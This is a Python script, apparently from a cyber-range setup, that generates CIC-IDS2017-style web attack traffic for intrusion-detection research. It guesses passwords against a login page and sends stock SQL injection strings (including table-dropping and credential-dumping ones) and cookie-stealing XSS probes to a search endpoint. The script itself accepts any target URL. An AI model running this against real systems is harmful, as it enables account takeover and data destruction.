"""Web attacks against the range's intranet app: login guessing, SQL injection and XSS probes, the three
kinds of web attack in CIC-IDS2017.

    python3 webattack.py <base-url> [seconds]

Runs only inside the --internal range network (the controller refuses any other target).
"""
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

base = sys.argv[1].rstrip("/")
seconds = float(sys.argv[2]) if len(sys.argv) > 2 else 45
SQLI = ["' OR '1'='1", "1' OR 1=1--", "admin'--", "' UNION SELECT username, password FROM users--",
        "1; DROP TABLE users", "' AND SLEEP(5)--"]
XSS = ["<script>alert(1)</script>", "<img src=x onerror=alert(document.cookie)>", "\"><svg onload=alert(1)>",
       "javascript:alert(1)"]
PASSWORDS = [line.strip() for line in open("/opt/wr/passwords.txt")] if __name__ == "__main__" else []


def hit(url, data=None):
    try:
        with urllib.request.urlopen(urllib.request.Request(url, data=data), timeout=3) as r:
            return r.status
    except urllib.error.HTTPError as e:
        return e.code
    except OSError:
        return "-"


end, i = time.time() + seconds, 0
while time.time() < end:
    kind = ("login", "sqli", "xss")[i % 3]
    if kind == "login":
        pw = PASSWORDS[i % len(PASSWORDS)]
        code = hit(base + "/login", urllib.parse.urlencode({"user": "alice", "password": pw}).encode())
        print(f"login alice:{pw} -> {code}", flush=True)
    else:
        p = (SQLI if kind == "sqli" else XSS)[i % (len(SQLI) if kind == "sqli" else len(XSS))]
        code = hit(base + "/search?q=" + urllib.parse.quote(p))
        print(f"{kind} {p} -> {code}", flush=True)
    i += 1
    time.sleep(0.15)
print(f"web attack: {i} requests sent", flush=True)
